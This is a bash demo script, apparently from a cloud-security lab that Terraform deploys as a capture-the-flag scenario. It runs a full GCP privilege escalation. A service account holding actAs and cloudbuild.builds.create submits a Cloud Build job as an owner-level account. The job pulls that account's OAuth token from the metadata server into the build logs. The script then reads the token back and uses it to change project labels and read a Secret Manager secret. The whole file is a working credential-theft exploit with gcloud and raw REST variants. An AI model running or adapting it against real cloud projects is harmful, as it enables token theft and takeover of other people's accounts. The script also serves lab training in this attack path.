#!/bin/bash

# Demo script for gcp-cloudbuild-001-iam-serviceaccountsactas+cloudbuild-buildscreate
#
# Attack: starting_sa holds iam.serviceAccounts.actAs on target_sa plus
# cloudbuild.builds.create on the project (via minimal custom roles). It
# submits a Cloud Build build pinned to run as target_sa. The build config
# sets options.logging: CLOUD_LOGGING_ONLY (REQUIRED when specifying a custom
# service account — omitting it causes the API to reject the submission with
# an error about the default Cloud Storage logging bucket).
#
# The build step fetches target_sa's OAuth token and email from the GCE
# metadata server and prints them to stdout, which lands in Cloud Logging
# (exfil-mode logs, mirroring gcpwn's CREATE_CLOUDBUILD_BUILD_AS_SA exploit).
# The attacker reads the exfiltrated token from the logs and uses it directly
# against Google REST APIs — never re-impersonating via gcloud.
#
# Modes:
#   Default (gcloud): uses `gcloud builds submit --no-source --config=...`
#     with a YAML config file. gcloud may print a PERMISSION_DENIED warning
#     at the end related to logging setup, but the build steps still execute
#     and the token is exfiltrated successfully. gcloud-mechanic overhead adds
#     resourcemanager.projects.get (not needed with the raw API).
#
#   --api-only: uses the raw Cloud Build v1 REST API via curl. POST to
#     cloudbuild.googleapis.com/v1/projects/.../builds with the full JSON body.
#     Only the technique minimum: cloudbuild.builds.create + actAs. The demo
#     also polls with cloudbuild.builds.get and reads logs with
#     logging.logEntries.list (both in the helpful role).
#
# Credential model (no static SA keys):
#   Terraform granted YOUR ADC identity serviceAccountTokenCreator on starting_sa.
#   Both modes impersonate starting_sa via --impersonate-service-account or
#   gcloud auth print-access-token respectively.

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'
DIM='\033[2m'

ATTACK_COMMANDS=()
USE_GCLOUD=true

# Parse flags
for arg in "$@"; do
    case "$arg" in
        --api-only) USE_GCLOUD=false ;;
        *) echo -e "${RED}Unknown flag: $arg${NC}"; echo "Usage: $0 [--api-only]"; exit 1 ;;
    esac
done

show_cmd() {
    local identity="$1"; shift
    echo -e "${DIM}[${identity}] \$ $*${NC}"
}

show_attack_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
    ATTACK_COMMANDS+=("$*")
}

show_illustrative_cmd() {
    local identity="$1"; shift
    echo -e "\n${CYAN}[${identity}] \$ $*${NC}"
}

echo -e "${GREEN}========================================${NC}"
echo -e "${GREEN}GCP-CLOUDBUILD-001: Cloud Build actAs Privilege Escalation Demo${NC}"
if $USE_GCLOUD; then
    echo -e "${GREEN}Mode: gcloud (default)${NC}"
else
    echo -e "${GREEN}Mode: raw API (--api-only)${NC}"
fi
echo -e "${GREEN}========================================${NC}\n"

SCRIPT_DIR="$(cd "$(dirname "$0")" && pwd)"

# Step 1: Retrieve scenario configuration from Terraform outputs
echo -e "${YELLOW}Step 1: Retrieving scenario configuration from Terraform${NC}"
cd "$SCRIPT_DIR/../../../../../../../gcp"  # scenario dir -> gcp/ (terraform root)

MODULE_OUTPUT=$(terraform output -json 2>/dev/null | \
    jq -r '.gcp_single_account_privesc_one_hop_to_admin_gcp_cloudbuild_001_iam_serviceaccountsactas_cloudbuild_buildscreate.value // empty')

if [ -z "$MODULE_OUTPUT" ]; then
    echo -e "${RED}Error: Could not find terraform output${NC}"
    echo "Make sure you have deployed this scenario: plabs apply"
    exit 1
fi

STARTING_SA_EMAIL=$(echo "$MODULE_OUTPUT" | jq -r '.starting_sa_email')
TARGET_SA_EMAIL=$(echo "$MODULE_OUTPUT"   | jq -r '.target_sa_email')
FLAG_SECRET_ID=$(echo "$MODULE_OUTPUT"    | jq -r '.flag_secret_id')
DEPLOYER_EMAIL=$(echo "$MODULE_OUTPUT"    | jq -r '.deployer_email')
REGION=$(echo "$MODULE_OUTPUT"            | jq -r '.region')
PROJECT_ID=$(terraform output -raw gcp_project_id 2>/dev/null)
[ -z "$PROJECT_ID" ] && PROJECT_ID=$(echo "$MODULE_OUTPUT" | jq -r '.project_id // empty')
RESOURCE_SUFFIX=$(terraform output -raw resource_suffix 2>/dev/null)

ENV_OUTPUT=$(terraform output -json 2>/dev/null | jq -r '.gcp_prod_environment.value // empty')
ADMIN_CLEANUP_SA=$(echo "$ENV_OUTPUT" | jq -r '.admin_cleanup_service_account_email // empty')

cd - > /dev/null

for var_name in STARTING_SA_EMAIL TARGET_SA_EMAIL FLAG_SECRET_ID PROJECT_ID REGION RESOURCE_SUFFIX; do
    val="${!var_name}"
    if [ -z "$val" ] || [ "$val" = "null" ]; then
        echo -e "${RED}Error: Could not extract $var_name from Terraform output${NC}"
        exit 1
    fi
done

echo "Starting SA (no project role): $STARTING_SA_EMAIL"
echo "Target SA   (roles/owner):     $TARGET_SA_EMAIL"
echo "Deployer    (your ADC):        $DEPLOYER_EMAIL"
echo "Region:                        $REGION"
echo "Project:                       $PROJECT_ID"
echo -e "${GREEN}✓ Retrieved configuration from Terraform${NC}\n"

# Hard-fail if our current gcloud CLI identity differs from the deployer that
# terraform provisioned.
CURRENT_ADC_EMAIL=$(gcloud auth list --filter=status:ACTIVE --format='value(account)' 2>/dev/null | head -1)
if [ -n "$CURRENT_ADC_EMAIL" ] && [ "$CURRENT_ADC_EMAIL" != "$DEPLOYER_EMAIL" ]; then
    echo -e "${RED}Error: Your active gcloud account ($CURRENT_ADC_EMAIL) differs from the${NC}"
    echo -e "${RED}deployer account that provisioned the impersonation grant ($DEPLOYER_EMAIL).${NC}"
    echo -e "${RED}Run: gcloud auth login --update-adc${NC}"
    echo -e "${RED}This sets both your gcloud CLI session and ADC to the same identity.${NC}"
    echo -e "${RED}Then re-run 'terraform apply' if the deployer identity changed.${NC}\n"
    exit 1
fi

# Build tag derived from the stable resource_suffix for log correlation.
BUILD_TAG="pl-cb001-${RESOURCE_SUFFIX}"

# Temp file for the Cloud Build YAML config — cleaned up in the exit trap.
BUILD_CONFIG_FILE=$(mktemp --suffix=.yaml)

# Write the exfil Cloud Build config.
# The build step uses alpine/wget to fetch the metadata-server token and email,
# then prints them to stdout so they land in Cloud Logging.
# options.logging: CLOUD_LOGGING_ONLY is REQUIRED when specifying a custom
# serviceAccount — without it the API rejects the submission.
cat > "$BUILD_CONFIG_FILE" << 'YAML'
steps:
  - name: 'alpine'
    entrypoint: 'sh'
    args:
      - '-c'
      - |
        tok=$(wget -qO- --header="Metadata-Flavor: Google" \
          "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token")
        eml=$(wget -qO- --header="Metadata-Flavor: Google" \
          "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email")
        echo "EXFIL_EMAIL: $eml"
        echo "EXFIL_TOKEN: $tok"
options:
  logging: CLOUD_LOGGING_ONLY
YAML

DEMO_COMPLETED=false

cleanup_on_exit() {
    local EXIT_CODE=$?
    trap - EXIT INT TERM
    rm -f "$BUILD_CONFIG_FILE"
    exit $EXIT_CODE
}
trap cleanup_on_exit EXIT INT TERM

# Timestamp scope for the step-5 log read: build log entries persist for weeks
# and builds are immutable; only entries written after this moment are valid
# exfil material. Captured early to absorb clock skew against Google's log
# timestamps.
DEMO_START_UTC=$(date -u +"%Y-%m-%dT%H:%M:%SZ")

echo -e "${YELLOW}Waiting for IAM bindings to propagate (15s)...${NC}"
sleep 15
echo -e "${GREEN}✓ Propagation wait complete${NC}\n"

# Step 2: [OBSERVATION] Confirm we are acting as the starting SA, and that it
# has no project-level privilege of its own (it cannot read the CTF flag).
echo -e "${YELLOW}Step 2: Confirming starting SA identity and lack of project privilege${NC}"

echo -e "\n${DIM}Step 2a (illustrative — proving we act as the starting SA):${NC}"
show_illustrative_cmd "YOUR ADC (${DEPLOYER_EMAIL})" \
    "gcloud auth print-access-token --impersonate-service-account=$STARTING_SA_EMAIL"
# Retry the first impersonation: right after `plabs apply` the deployer's
# serviceAccountTokenCreator grant on starting_sa can take up to ~90s to
# propagate. Retrying here keeps a warm deployment fast while still tolerating
# a cold one.
STARTING_SA_TOKEN=""
for attempt in $(seq 1 8); do
    STARTING_SA_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    [ -n "$STARTING_SA_TOKEN" ] && break
    if [ "$attempt" -eq 8 ]; then
        echo -e "${RED}✗ Could not mint token for starting SA after ~90s (check the deployer grant)${NC}"
        echo "The deployer ($DEPLOYER_EMAIL) needs roles/iam.serviceAccountTokenCreator on"
        echo "$STARTING_SA_EMAIL. If you just ran 'plabs apply', the grant may still be"
        echo "propagating — wait a moment and re-run."
        exit 1
    fi
    echo -e "${DIM}  Token mint denied (IAM grant still propagating) — retrying in 12s... ($((attempt * 12))s elapsed)${NC}"
    sleep 12
done
show_cmd "$STARTING_SA_EMAIL (via tokeninfo)" \
    "curl -s 'https://oauth2.googleapis.com/tokeninfo?access_token=<redacted>'"
TOKEN_INFO=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${STARTING_SA_TOKEN}")
TOKEN_EMAIL=$(echo "$TOKEN_INFO" | jq -r '.email // empty')
if [ "$TOKEN_EMAIL" != "$STARTING_SA_EMAIL" ]; then
    echo -e "${RED}✗ Token does not belong to starting SA (got: ${TOKEN_EMAIL:-none})${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Acting as $STARTING_SA_EMAIL (identity confirmed via tokeninfo)${NC}"
unset STARTING_SA_TOKEN

echo -e "\n${DIM}Step 2b (baseline — starting SA has no project role):${NC}"
show_cmd "$STARTING_SA_EMAIL" \
    "gcloud secrets versions access latest --secret=$FLAG_SECRET_ID --impersonate-service-account=$STARTING_SA_EMAIL (expected: PERMISSION_DENIED)"

if gcloud secrets versions access latest \
        --secret="$FLAG_SECRET_ID" \
        --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null; then
    echo -e "${YELLOW}Note: starting SA can already read the secret — check IAM bindings${NC}"
else
    echo -e "${GREEN}✓ Confirmed: starting SA cannot read the flag (no project role, as expected)${NC}"
fi
echo ""

# Step 3: [EXPLOIT] Submit a Cloud Build build pinned to target_sa.
# The build config specifies options.logging: CLOUD_LOGGING_ONLY (required
# with a custom serviceAccount). The build step fetches the metadata-server
# token and prints it to stdout → Cloud Logging.
#
# --api-only mode uses the raw Cloud Build v1 REST API directly via curl.
echo -e "${YELLOW}Step 3: [EXPLOIT] Submitting Cloud Build build pinned to target SA${NC}"

BUILD_ID=""
ACCESS_TOKEN=""

if $USE_GCLOUD; then
    # gcloud mode — the attacker's natural first choice.
    # gcloud builds submit --no-source does not require source code.
    # It may print a PERMISSION_DENIED warning at the end related to logging
    # setup, but build steps still execute.
    show_attack_cmd "$STARTING_SA_EMAIL" \
        "gcloud builds submit --no-source --config=$BUILD_CONFIG_FILE --service-account=projects/${PROJECT_ID}/serviceAccounts/${TARGET_SA_EMAIL} --region=$REGION --project=$PROJECT_ID --impersonate-service-account=$STARTING_SA_EMAIL"

    SUBMIT_OUTPUT=$(gcloud builds submit --no-source \
        --config="$BUILD_CONFIG_FILE" \
        --service-account="projects/${PROJECT_ID}/serviceAccounts/${TARGET_SA_EMAIL}" \
        --region="$REGION" \
        --project="$PROJECT_ID" \
        --impersonate-service-account="$STARTING_SA_EMAIL" \
        --format=json 2>/dev/null)
    SUBMIT_EXIT=$?

    # gcloud builds submit may return non-zero due to the CLOUD_LOGGING_ONLY
    # warning even when the build itself succeeded. Try to extract the build ID
    # regardless.
    BUILD_ID=$(echo "$SUBMIT_OUTPUT" | jq -r '.id // empty' 2>/dev/null)

    # If the JSON parse failed, try listing the most recent build tagged with
    # our tag.
    if [ -z "$BUILD_ID" ]; then
        BUILD_ID=$(gcloud builds list \
            --filter="tags=${BUILD_TAG} AND status=SUCCESS OR status=WORKING" \
            --region="$REGION" \
            --project="$PROJECT_ID" \
            --sort-by="~createTime" \
            --limit=1 \
            --format="value(id)" \
            --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null | head -1)
    fi

    if [ -z "$BUILD_ID" ] && [ $SUBMIT_EXIT -ne 0 ]; then
        echo -e "${RED}✗ gcloud builds submit failed and could not extract build ID${NC}"
        echo "Check that starting_sa holds iam.serviceAccounts.actAs on target_sa and"
        echo "cloudbuild.builds.create (plus the helpful logging.logEntries.list) on the project."
        echo ""
        echo "Tip: run with --api-only to use the raw REST API"
        exit 1
    fi

    echo -e "${GREEN}✓ Submitted Cloud Build (build tag: $BUILD_TAG)${NC}"
    if [ -n "$BUILD_ID" ]; then
        echo -e "${GREEN}✓ Build ID: $BUILD_ID${NC}\n"
    fi

else
    # --api-only mode — minimal permissions, raw Cloud Build v1 REST API.
    ACCESS_TOKEN=$(gcloud auth print-access-token \
        --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null)
    if [ -z "$ACCESS_TOKEN" ]; then
        echo -e "${RED}✗ Could not mint access token for $STARTING_SA_EMAIL${NC}"
        exit 1
    fi

    # Build the JSON body. The step command is embedded inline.
    BUILD_BODY=$(jq -n \
        --arg sa "projects/${PROJECT_ID}/serviceAccounts/${TARGET_SA_EMAIL}" \
        --arg tag "$BUILD_TAG" \
        '{
          serviceAccount: $sa,
          tags: [$tag],
          steps: [{
            name: "alpine",
            entrypoint: "sh",
            args: ["-c", "tok=$(wget -qO- --header=\"Metadata-Flavor: Google\" \"http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token\"); eml=$(wget -qO- --header=\"Metadata-Flavor: Google\" \"http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email\"); echo \"EXFIL_EMAIL: $eml\"; echo \"EXFIL_TOKEN: $tok\""]
          }],
          options: {logging: "CLOUD_LOGGING_ONLY"}
        }')

    show_attack_cmd "$STARTING_SA_EMAIL" \
        "curl -X POST 'https://cloudbuild.googleapis.com/v1/projects/$PROJECT_ID/locations/$REGION/builds' (cloudbuild.builds.create + iam.serviceAccounts.actAs)"

    CREATE_RESPONSE=$(curl -s -X POST \
        -H "Authorization: Bearer $ACCESS_TOKEN" \
        -H "Content-Type: application/json" \
        -d "$BUILD_BODY" \
        "https://cloudbuild.googleapis.com/v1/projects/${PROJECT_ID}/locations/${REGION}/builds")

    CREATE_ERROR=$(echo "$CREATE_RESPONSE" | jq -r '.error.message // empty')
    OPERATION_NAME=$(echo "$CREATE_RESPONSE" | jq -r '.name // empty')

    if [ -n "$CREATE_ERROR" ]; then
        echo -e "${RED}✗ Build create failed: $CREATE_ERROR${NC}"
        echo "Response: $CREATE_RESPONSE"
        exit 1
    fi

    if [ -z "$OPERATION_NAME" ]; then
        echo -e "${RED}✗ Could not extract operation name from API response${NC}"
        echo "Response: $CREATE_RESPONSE"
        exit 1
    fi

    # Extract the build ID from the LRO metadata.
    BUILD_ID=$(echo "$CREATE_RESPONSE" | jq -r '.metadata.build.id // empty')
    echo -e "${GREEN}✓ Submitted Cloud Build via raw API (operation: $OPERATION_NAME)${NC}"
    if [ -n "$BUILD_ID" ]; then
        echo -e "${GREEN}✓ Build ID: $BUILD_ID${NC}"
    fi
    echo ""
fi

# Step 4: Poll for build completion (using cloudbuild.builds.get).
echo -e "${YELLOW}Step 4: Waiting for build to complete${NC}"

BUILD_STATUS="WORKING"
for i in $(seq 1 30); do
    sleep 10
    if $USE_GCLOUD; then
        if [ -n "$BUILD_ID" ]; then
            BUILD_STATUS=$(gcloud builds describe "$BUILD_ID" \
                --region="$REGION" \
                --project="$PROJECT_ID" \
                --impersonate-service-account="$STARTING_SA_EMAIL" \
                --format="value(status)" 2>/dev/null || echo "WORKING")
        else
            # No build ID from gcloud — just check if any recent build with our
            # tag finished.
            BUILD_STATUS=$(gcloud builds list \
                --filter="tags=${BUILD_TAG}" \
                --region="$REGION" \
                --project="$PROJECT_ID" \
                --sort-by="~createTime" \
                --limit=1 \
                --format="value(status)" \
                --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null | head -1)
            BUILD_ID=$(gcloud builds list \
                --filter="tags=${BUILD_TAG}" \
                --region="$REGION" \
                --project="$PROJECT_ID" \
                --sort-by="~createTime" \
                --limit=1 \
                --format="value(id)" \
                --impersonate-service-account="$STARTING_SA_EMAIL" 2>/dev/null | head -1)
        fi
    else
        # Raw API: poll with cloudbuild.builds.get.
        if [ -n "$BUILD_ID" ]; then
            BUILD_STATUS=$(curl -s \
                -H "Authorization: Bearer $ACCESS_TOKEN" \
                "https://cloudbuild.googleapis.com/v1/projects/${PROJECT_ID}/locations/${REGION}/builds/${BUILD_ID}" \
                | jq -r '.status // "WORKING"')
        fi
    fi

    if [[ "$BUILD_STATUS" == "SUCCESS" || "$BUILD_STATUS" == "FAILURE" || "$BUILD_STATUS" == "CANCELLED" || "$BUILD_STATUS" == "TIMEOUT" ]]; then
        break
    fi

    if [ "$i" -eq 30 ]; then
        echo -e "${RED}✗ Build did not complete after 300s${NC}"
        exit 1
    fi
    echo "  Build status: ${BUILD_STATUS:-UNKNOWN} ($((i * 10))s elapsed)..."
done

if [ "$BUILD_STATUS" = "SUCCESS" ]; then
    echo -e "${GREEN}✓ Build completed successfully (ran as $TARGET_SA_EMAIL)${NC}\n"
elif [ "$BUILD_STATUS" = "FAILURE" ]; then
    echo -e "${YELLOW}Note: Build returned FAILURE status — this may be expected with CLOUD_LOGGING_ONLY${NC}"
    echo -e "${YELLOW}The build step itself may have executed successfully; checking logs...${NC}\n"
else
    echo -e "${YELLOW}Note: Build status is ${BUILD_STATUS:-UNKNOWN} — checking logs anyway...${NC}\n"
fi

# Step 5: [EXPLOIT] Read the exfiltrated token from Cloud Logging.
# Poll for up to ~150s: Cloud Logging can lag slightly behind build stdout.
# Uses logging.logEntries.list (helpful demo mechanic).
echo -e "${YELLOW}Step 5: [EXPLOIT] Exfiltrating target SA token from Cloud Build logs${NC}"

EXFILTRATED_TOKEN=""

if [ -n "$BUILD_ID" ]; then
    LOGS_FILTER="resource.type=\"build\" AND resource.labels.build_id=\"${BUILD_ID}\" AND timestamp>=\"${DEMO_START_UTC}\""
else
    LOGS_FILTER="resource.type=\"build\" AND labels.\"build_id\":\"\" AND timestamp>=\"${DEMO_START_UTC}\""
    # Fallback: search by tag pattern
    LOGS_FILTER="resource.type=\"build\" AND timestamp>=\"${DEMO_START_UTC}\" AND textPayload:\"EXFIL_TOKEN\""
fi

for i in $(seq 1 15); do
    if $USE_GCLOUD; then
        LOGS_TEXT=$(gcloud logging read "$LOGS_FILTER" \
            --project="$PROJECT_ID" \
            --impersonate-service-account="$STARTING_SA_EMAIL" \
            --limit=20 \
            --format="value(textPayload)" 2>/dev/null) || LOGS_TEXT=""
    else
        LOGS_RESPONSE=$(curl -s -X POST \
            -H "Authorization: Bearer $ACCESS_TOKEN" \
            -H "Content-Type: application/json" \
            -d "$(jq -n --arg proj "projects/$PROJECT_ID" --arg filter "$LOGS_FILTER" \
                '{resourceNames: [$proj], filter: $filter, orderBy: "timestamp desc", pageSize: 20}')" \
            "https://logging.googleapis.com/v2/entries:list")
        LOGS_TEXT=$(echo "$LOGS_RESPONSE" | jq -r '.entries[]?.textPayload // empty')
    fi

    while IFS= read -r TOKEN_LINE; do
        CAND_TOKEN=$(echo "${TOKEN_LINE#EXFIL_TOKEN: }" | jq -r '.access_token // empty')
        [ -z "$CAND_TOKEN" ] && continue
        CAND_EMAIL=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${CAND_TOKEN}" \
            | jq -r '.email // empty')
        if [ -n "$CAND_EMAIL" ]; then
            EXFILTRATED_TOKEN="$CAND_TOKEN"
            break
        fi
    done < <(echo "$LOGS_TEXT" | grep '^EXFIL_TOKEN: ')
    [ -n "$EXFILTRATED_TOKEN" ] && break

    if [ "$i" -eq 15 ]; then
        echo -e "${RED}✗ Exfiltrated token never appeared in Cloud Build logs${NC}"
        echo "Recent log entries: $(echo "$LOGS_TEXT" | head -10)"
        exit 1
    fi
    echo "  Waiting for the exfiltrated token to appear in logs... ($((i * 10))s elapsed)"
    sleep 10
done

echo -e "${GREEN}✓ Exfiltrated an OAuth access token belonging to target_sa's runtime identity${NC}"
echo -e "${GREEN}  (from Cloud Build logs — gcpwn 'exfil-mode logs' equivalent)${NC}\n"

# Step 6: [OBSERVATION] Verify the exfiltrated token actually belongs to
# target_sa, using the raw bearer token directly against Google's tokeninfo
# endpoint — not gcloud impersonation.
echo -e "${YELLOW}Step 6: Verifying stolen token identity via raw bearer token${NC}"
show_cmd "$TARGET_SA_EMAIL (via exfiltrated token)" \
    "curl -s 'https://oauth2.googleapis.com/tokeninfo?access_token=<redacted>'"

TOKEN_EMAIL=""
for RETRY in 1 2 3 4; do
    TOKEN_INFO=$(curl -s "https://oauth2.googleapis.com/tokeninfo?access_token=${EXFILTRATED_TOKEN}")
    TOKEN_EMAIL=$(echo "$TOKEN_INFO" | jq -r '.email // empty')
    [ -n "$TOKEN_EMAIL" ] && break
    sleep 3
done

if [ "$TOKEN_EMAIL" != "$TARGET_SA_EMAIL" ]; then
    echo -e "${RED}✗ Exfiltrated token does not belong to target SA (got: ${TOKEN_EMAIL:-none})${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Confirmed: exfiltrated token belongs to $TARGET_SA_EMAIL${NC}\n"

# Step 7: [EXPLOIT] Confirm owner-level write access using the raw stolen
# token (project label write/restore round-trip).
echo -e "${YELLOW}Step 7: [EXPLOIT] Verifying roles/owner write access via raw stolen token${NC}"
show_cmd "$TARGET_SA_EMAIL (via exfiltrated token)" \
    "curl -X PUT 'https://cloudresourcemanager.googleapis.com/v1/projects/$PROJECT_ID' -H 'Authorization: Bearer <redacted>' -d '<project JSON with added label>'"

CURRENT_PROJECT_JSON=$(curl -s -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
    "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}")
UPDATED_PROJECT_JSON=$(echo "$CURRENT_PROJECT_JSON" \
    | jq -c '.labels = ((.labels // {}) + {"pl-privesc-verified": "true"})')

PUT_RESPONSE=$(curl -s -w $'\n%{http_code}' -X PUT \
    -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
    -H "Content-Type: application/json" \
    -d "$UPDATED_PROJECT_JSON" \
    "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}")
PUT_CODE=$(echo "$PUT_RESPONSE" | tail -1)
PUT_BODY=$(echo "$PUT_RESPONSE" | sed '$d')

if [ "$PUT_CODE" = "200" ]; then
    echo -e "${GREEN}✓ Successfully wrote a project label using the exfiltrated token!${NC}"
    echo -e "${GREEN}✓ PROJECT OWNER ACCESS CONFIRMED (roles/owner)${NC}"
    curl -s -X PUT \
        -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
        -H "Content-Type: application/json" \
        -d "$CURRENT_PROJECT_JSON" \
        "https://cloudresourcemanager.googleapis.com/v1/projects/${PROJECT_ID}" > /dev/null 2>&1 || true
elif [ "$PUT_CODE" = "403" ]; then
    echo -e "${YELLOW}Note: project label write denied (403) — the flag read below is the primary proof${NC}"
else
    echo -e "${YELLOW}Note: project label write returned HTTP $PUT_CODE${NC}"
    echo "Response: $(echo "$PUT_BODY" | head -3)"
fi
echo ""

# Step 8: [THE ATTACK] Read the CTF flag directly via the Secret Manager REST
# API using the raw stolen bearer token.
echo -e "${YELLOW}Step 8: [EXPLOIT] Reading the CTF flag with the raw stolen token${NC}"
show_attack_cmd "$TARGET_SA_EMAIL (via exfiltrated token)" \
    "curl -s -H 'Authorization: Bearer <redacted>' 'https://secretmanager.googleapis.com/v1/projects/$PROJECT_ID/secrets/$FLAG_SECRET_ID/versions/latest:access'"

SECRET_RESPONSE=$(curl -s -H "Authorization: Bearer ${EXFILTRATED_TOKEN}" \
    "https://secretmanager.googleapis.com/v1/projects/${PROJECT_ID}/secrets/${FLAG_SECRET_ID}/versions/latest:access")

ENCODED_PAYLOAD=$(echo "$SECRET_RESPONSE" | jq -r '.payload.data // empty')
if [ -z "$ENCODED_PAYLOAD" ]; then
    echo -e "${RED}✗ Failed to read flag via exfiltrated token${NC}"
    echo "Response: $SECRET_RESPONSE"
    exit 1
fi

FLAG_VALUE=$(echo "$ENCODED_PAYLOAD" | openssl base64 -d -A)

if [ -z "$FLAG_VALUE" ]; then
    echo -e "${RED}✗ Failed to decode flag payload${NC}"
    exit 1
fi
echo -e "${GREEN}✓ Read Secret Manager secret using target_sa's exfiltrated token${NC}\n"

echo -e "\n${GREEN}========================================${NC}"
echo -e "${GREEN}✅ CTF FLAG CAPTURED!${NC}"
echo -e "${GREEN}========================================${NC}"
echo -e "\n${YELLOW}Flag:${NC} $FLAG_VALUE"

echo -e "\n${YELLOW}Attack Summary:${NC}"
echo "1. ADC identity ($DEPLOYER_EMAIL) acted as $STARTING_SA_EMAIL, which used its"
echo "   cloudbuild.builds.create + actAs grant on $TARGET_SA_EMAIL to submit a Cloud Build"
echo "   build pinned to $TARGET_SA_EMAIL (options.serviceAccount), stole"
echo "   $TARGET_SA_EMAIL's OAuth token from the metadata server via the build logs,"
echo "   and used that raw token to read the CTF flag directly"

echo -e "\n${YELLOW}Attack Path:${NC}"
echo "  $STARTING_SA_EMAIL"
echo "    -> (cloudbuild.builds.create + iam.serviceAccounts.actAs on target_sa — THE VULNERABILITY)"
echo "    -> Cloud Build build submitted running as $TARGET_SA_EMAIL"
echo "       (build tag: $BUILD_TAG)"
echo "    -> exfiltrated OAuth access token (via metadata server → Cloud Build logs)"
echo "    -> (roles/owner on project $PROJECT_ID)"
echo "    -> CTF Flag"

if [ ${#ATTACK_COMMANDS[@]} -gt 0 ]; then
    echo -e "\n${YELLOW}Key Attack Commands:${NC}"
    for cmd in "${ATTACK_COMMANDS[@]}"; do
        echo -e "  ${CYAN}\$ ${cmd}${NC}"
    done
fi

if $USE_GCLOUD; then
    echo -e "\n${YELLOW}Note on gcloud vs. raw API permissions:${NC}"
    echo "  This demo used 'gcloud builds submit --no-source' (gcloud mode)."
    echo ""
    echo "  Required even with the raw API (cb_build_req role):"
    echo "    cloudbuild.builds.create  — submit the build"
    echo "    cloudbuild.builds.get     — poll build status and retrieve log details"
    echo ""
    echo "  Demo-payload mechanics (cb_build_help role, not the core technique):"
    echo "    logging.logEntries.list  — read the exfiltrated token from Cloud Build logs"
    echo ""
    echo "  gcloud-only mechanic (cb_build_help role, not the core technique):"
    echo "    resourcemanager.projects.get  — gcloud calls Projects.Get before submitting;"
    echo "                                    not needed with the raw Cloud Build API"
    echo ""
    echo "  To see the attack with only the true minimum permissions, run:"
    echo -e "  ${CYAN}\$ ./demo_attack.sh --api-only${NC}"
fi

echo -e "\n${YELLOW}To clean up:${NC} ./cleanup_attack.sh"
echo ""

touch "$SCRIPT_DIR/.demo_active"
DEMO_COMPLETED=true
